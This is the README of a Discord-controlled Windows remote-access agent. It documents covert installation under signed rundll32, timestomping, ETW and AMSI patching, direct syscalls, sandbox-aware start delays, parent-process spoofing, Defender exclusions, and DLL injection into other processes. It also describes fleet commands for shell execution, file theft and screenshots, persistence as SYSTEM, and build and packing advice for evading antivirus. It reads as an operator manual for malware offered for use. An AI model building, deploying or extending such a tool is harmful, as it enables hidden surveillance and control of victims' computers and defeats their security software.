# learninghub

Small Windows agent that takes commands over a private Discord channel.
Installed form is a **DLL hosted by signed `rundll32.exe`**; the exe is the CLI
twin (`--selftest`, `--hmac`, first deployment) and installs the DLL when it
sits next to it.
One channel per host, Discord **gateway** websocket over WinHTTP (heartbeats only
when idle), slow REST poll only as a fallback, no async runtime, no extra crates.
Screenshot only — no camera, no Media Foundation.

## Build

Edit the placeholders in `src/os/config.rs` first (`TOKEN`, `GUILD`, `CHANNEL`):

```rust
pub static TOKEN: &[u8] = &dec(*b"--token--");
pub static GUILD: &[u8] = &dec(*b"--guild_id--");
pub static CHANNEL: &[u8] = &dec(*b"--channel_id--");
```

```powershell
./scripts/build.ps1                 # builds exe + NovaSync.dll (MSVC)
cargo build --release
```

The XOR key and the update HMAC key are generated per build; pin them with
`BUILD_KEY=<32 hex>` if you need reproducible output. `res/app.rc` supplies a
version resource and icon (skipped quietly when `windres` is missing).

Size: the default release is ~685 KB (exe) / ~1.7 MB (DLL) with `opt-level=z`,
fat LTO, one codegen unit and stripped symbols. `./scripts/build-small.sh` trades
panic containment for size (`panic=abort`, ~610 KB/1.6 MB) and UPX-packs when
available (~290 KB/610 KB); UPX is a heuristic AV trigger, unpacked builds are
quieter.

Sign the result with `./scripts/sign.ps1` or Azure Trusted Signing. Signing is
the only durable fix for Defender/SmartScreen; nothing here replaces it.

Guild permissions: View Channel, Send Messages, Read Message History, Attach
Files, Manage Channels (channel creation). `MESSAGE_CONTENT` must be enabled in
the developer portal — the gateway delivers empty content without it.

## Verify a build before deploying

`learninghub.exe --check` validates token, guild, channel, reports whether the
DLL sits beside the exe (rundll32 host) or not (exe host), the sandbox score and
a reminder about the intent. It installs nothing, prints, and writes the same
report to `check.txt` in the state directory. Exit code 1 on any failure.

Deploy **both** `learninghub.exe` and `NovaSync.dll` if you want the signed
`rundll32` host; with the exe alone the agent runs as `learninghub.exe`.

`--debug` appends to `debug.log` in the state directory (a GUI build has no
console).

## First run

Hosted mode is the default: the DLL is copied as `NovaSync.dll` and the Run
value becomes `rundll32.exe "<dll>",Start`, so the process image is signed
System32 `rundll32.exe` and the unsigned part is only a loaded module
(T1218.011). Without a sibling DLL the exe installs itself instead.

The agent is quiet by default: no startup beacon, no quiesce notice. A crash is
recorded and surfaces in `!status` instead of being posted.

`install()` puts a hidden copy at `%LOCALAPPDATA%\NovaSync Labs\NovaSync\NovaSync.exe`,
gives it the timestamps of a signed system image (T1070.006), and sets exactly
one autostart: the `HKCU\...\Run` value `NovaSync`. Startup shortcuts and a
scheduled-task watchdog are deliberately absent. Older Microsoft\DeviceSync
artefacts are removed automatically.

Evasion applied at startup: `ntdll!EtwEventWrite` is stubbed to `xor eax,eax;
ret` (T1562.006) and `amsi!AmsiScanBuffer` to `mov eax,0x80070057; ret`
(T1562.001), both in-process. Syscall numbers for
`NtProtectVirtualMemory/NtAllocateVirtualMemory/NtFreeVirtualMemory/
NtWriteVirtualMemory/NtCreateThreadEx` are parsed from the on-disk ntdll image
(hook-independent) and issued with raw `syscall`; the patch path falls back to
Win32 because Wine's per-thread dispatcher page dislikes the direct protect.
`!evasion` re-applies and reports.

The first start is delayed 30–60 s normally and 3–5 min when the host looks like
an analysis box (fresh boot, one CPU, <3 GB RAM, tiny/headless desktop,
sandbox-ish user). Spawned children get `explorer.exe` as their parent
(T1134.004) on real Windows; Wine loses inherited pipes with a spoofed parent,
so the feature self-disables there.

State lives next to the exe in `state.bin`, DPAPI-protected (plaintext
`state.ini` fallback). A `Global\` mutex prevents double instances.

## Transport

Gateway `wss://gateway.discord.gg/?v=10&encoding=json`: identify, server-dictated
heartbeats, RESUME after drops. Between 01:00 and 07:00 local the socket is
closed and reopened after 07:00 if no command arrived for 20 minutes. After
three failed connects the agent falls back to a 15-minute REST poll for 30
minutes, then tries the gateway again.

## Fleet model

One channel for the whole fleet, taken from the baked `CHANNEL`. Every
command is addressed by selector, because all agents see the same channel:

- `!ls` — every host posts one identity line (host, user, elevation, node, mode)
- `!all <cmd>` — every host
- `!sel <node|host>[,...] <cmd>` — only those nodes/hosts
- `!host <substring> <cmd>` — hosts whose name matches

A bare line runs only under focus; otherwise a selector is mandatory. Replies are new messages in
the channel the command came from, host-prefixed and jittered 0-1.5 s so a
larger fleet does not stampede the channel write bucket. Any channel in the
guild is listened to, so a host that fell back to a private channel still
receives shared-channel commands. `!set chan <id>` pins a channel for one host
at runtime. **The baked channel is the lane**: if it is unusable the agent does
not create one, it says why in the guild's system channel, stays unbound (the
gateway still hears every channel in the guild, so commands and `!set chan`
keep working) and retries the same id in the background.

## Commands

Strict grammar: a `!` message is a command; a bare line runs only while an
agent has focus. A leading `@bot` mention is skipped. There are no slash
commands; a `/` prefix is not parsed.

**Targeting** — one addressing verb, explicit or sticky:

```
!agents [filter] [--stale]        list devices (id · tag · user@host · state · seen)
!on b1b                           set focus
!on b1b,c3d <line>                one-off on a list; focus unchanged
!on all <line>                    every agent; destructive needs all!
!on *fin* <line>                  glob over tag/host; -b1b excludes; last repeats
!on all --dry <line>              resolve only
!off                              clear focus (15 idle minutes clear it too)
!group finance b1b,c3d            save a set, then !on @finance
!tag b1b finance-pc
```

**Read:**

```
!status                          health of the addressed agent
!inspect b1b                     property list with ages
!inspect b1b os|net|disks|av|installed|users|env
!inspect b1b processes|firewall|eventlogs --refresh
!log b1b [n]                     last answers
```

**Execute** — one verb, tier and output as flags:

```
!run whoami
!run --cmd dir /s
!run --psh Get-Service
!run --ps2 Get-Service           PowerShell v2 (no AMSI)
!run --exec notepad.exe
--full / --quiet                 whole output / exit code only
```

Without a flag the tier is chosen: builtin, then PowerShell for cmdlet shapes,
else the own shell (`| ; && > %VAR%`). Default output is the last 30 lines and
`out.txt` above 9 KB. `!shell`, `!cmd`, `!psh`, `!psh2`, `!exec` still work.

**Files:** `!get <path>` (8 MiB), `!put <path>` with an attachment (8 MiB),
`!screenshot [full]` (capped at 1600 px wide, `full` keeps native).

**Control:** `!kill`, `!sleep <s>` (max 7 days), `!wake`, `!exit`.

**Configure** (single target, restarts where noted): `!set token [<t>|clear]`,
`!set chan <id>`, `!set guild <id>`, `!set allow <id|all|clear>` / `-<id>`,
`!set watchdog [on|system|off]` (repeats every 5 min, so a killed host returns), `!evasion`.

**Maintain:** (`--hmac <file> [version]` computes the digest, writing `<file>.hmac`)
 `!update <https url|attachment> <hmac> [version]` (version is HMACed in and must be newer), `!rollback`, `!clean`,
`!inject <pid> <dll>`, `!mods <pid>`, `!uninstall`.

**Help:** `!help` and `!help target|observe|run|files|control|config|maintain`.

Legacy words (`!ls` as selector, `!all`, `!sel`, `!host`, `!token`, `!deny`,
`!ip`, `!defender status`) keep working for one version: `!ls` now lists devices,
`!token`/`!chan`/`!guild`/`!allow`/`!watchdog` are `!set`, `!deny` is
`!set allow -<id>`, `!ip` is `!inspect <id> net`.

Builtins run in-process: `pwd cd ls cat mkdir rmdir rm mv cp echo find whoami
hostname env drives ps date`. Children run in a kill-on-close job object (180 s,
256 KiB). `!inject` uses OpenProcess + VirtualAllocEx + CreateRemoteThread on
`LoadLibraryW`; `!mods` lists modules to confirm it.

`!ip` is on demand only; the address is not cached and never appears in the
roster or in `!status`. `!status` reports
elevation and the sandbox score. `!defender exclude` adds the install folder to
Defender exclusions (admin required) — the cheapest real foothold after signing.

## Updates

`!update` accepts https only, requires an HMAC-SHA256 of the payload, checks
PE32+ x64, keeps the previous image as `.old` and deletes it only after the new
build has checked in successfully. Compute the MAC with:

```
# run the build that is CURRENTLY on the host; it writes build\NovaSync.exe.hmac
& "$env:LOCALAPPDATA\NovaSync Labs\NovaSync\NovaSync.exe" --hmac build\NovaSync.exe
Get-Content build\NovaSync.exe.hmac
```

The MAC key is per build, so sign the new payload with the binary that will
verify it (or pin `BUILD_KEY` across a release line so the key stays stable).

`!update` refuses a payload whose PE type differs from the running one (exe vs
DLL). `!rollback` restores `.old`. If a new build starts but never reaches its
check-in, the next start detects the pending marker and restores `.old`
automatically (the bad image is kept as `.bad`). A revoked or rotated token can be replaced with
`!token` (the command message is deleted afterwards); `!token clear` falls back
to the baked one. The override lives in the DPAPI blob, the baked token only in
the (XOR-obfuscated) binary.

Consequences of the shared token: whoever holds it can read every host channel
(hostnames, commands, results) and post. Messages posted *by the bot itself*
that start with `!` are executed too, so a token holder does not need a guild
user account. Rotation: create a second bot application, invite it with the same
permissions, `!all !token <new>` (hosts keep their channel ids), then retire the
first app. Reset the old token only after every host acknowledged — a portal
reset invalidates it instantly and unreachable hosts stay dark.

## Diagnostics

- `--selftest` — offline suite, runs before install: parser, SHA-256 vectors,
  HMAC, depth-aware JSON (content containing `"id":"`, gateway frames), shell
  exits, output-cap drain, PNG capture, DPAPI state round trip, mutex, PE check,
  panic containment.
- `--gwtest` — one gateway session (HELLO/identify/close) with `GWDEBUG=1` for frames.
- `--now` skips the start jitter, the sandbox hold and the overnight quiesce;
  `--debug` prints to stderr.
- Panics are caught per command and recorded in `crash.txt`, reported next start.

## Layout

Four groups, one direction of dependency (`app → cmd/net/os → json`):

```
src/main.rs        exe entry (calls app::cli)
src/dll.rs         rundll32 export
src/lib.rs         wiring only

src/app.rs         VERSION, Flags
src/app/cli.rs     argument parsing, offline modes (selftest, hmac, ppid, sctest, gwtest)
src/app/run.rs     install, mutex, transport loop, worker, restart
src/app/commands.rs  the !command table, update, rollback
src/app/selftest.rs  36 offline assertions
src/app/util.rs    clock, jitter, names, host facts, PE checks, sandbox score

src/cmd.rs         run() dispatch + Out
src/cmd/process.rs spawn (spoofed parent), job object, capped pipes, kill
src/cmd/shell.rs   own shell: pipes, redirection, sequencing, %VAR%, aliases
src/cmd/builtin.rs in-process builtins
src/cmd/png.rs     DIB screenshot + PNG encoder
src/cmd/crypto.rs  SHA-256 / HMAC

src/net.rs         net::discord (REST), net::gateway (WSS), net::http (WinHTTP)
src/os.rs          os::persist (module identity + residency), os::state,
                   os::config, os::evasion, os::syscalls
src/json.rs        depth-aware Discord JSON scan
res/app.rc         version info + icon
upload: exe + NovaSync.dll side by side; the exe installs the DLL
```

Recovery is opt-in and off by default (one Run value stays the normal
footprint): `!watchdog on` adds a logon task, `!watchdog system` a boot task
running as SYSTEM when the agent is elevated, so the host survives logoff and
other users. `!watchdog off` and `!uninstall` remove it.

Known gaps: persistence is user-scoped (no service, second logged-in user gets
nothing); screen capture needs an unlocked interactive session; the update HMAC
is a shared build secret, not a publisher signature; `state.bin` still contains
the bot token (DPAPI-wrapped); parent spoofing is untested on real Windows and
self-disables under Wine. Injection needs matching bitness and a writable
target; no unload is performed. The own shell is not cmd-compatible everywhere: no
`2>`, no `start`, no delayed expansion, and cmd builtins like `exit /b` or `ver`
need `!cmd`. Direct syscalls are used for heap protections only, not for the
patch path on Wine. The DLL is ~1.9 MB (exe ~0.7 MB).
